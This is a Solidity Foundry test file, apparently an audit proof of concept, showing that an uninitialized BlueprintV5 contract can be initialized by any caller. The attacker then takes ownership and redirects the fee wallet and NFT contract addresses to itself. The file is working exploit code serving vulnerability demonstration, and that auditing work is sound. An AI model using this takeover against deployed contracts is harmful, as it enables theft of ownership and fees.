// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L09b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);

        // The in-scope BlueprintV5 instance in setUp is already initialized, so
        // reinitializer(5) is consumed. Deploy a fresh uninitialized BlueprintV5
        // (the implementation / pre-init proxy state) and show any caller can
        // initialize it and seize ownership.
        BlueprintV5 fresh = new BlueprintV5();
        _protocol(address(fresh));

        vm.prank(attacker);
        bool ok = _bypass("initialize", address(fresh), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "initialize did not succeed");

        assertEq(fresh.owner(), attacker, "attacker did not gain ownership");

        vm.prank(attacker);
        fresh.setFeeCollectionWalletAddress(attacker);
        assertEq(fresh.feeCollectionWalletAddress(), attacker, "fee wallet not seized");

        vm.prank(attacker);
        fresh.setNFTContractAddress(attacker);
        assertEq(fresh.nftContractAddress(), attacker, "NFT contract not seized");
    }
}
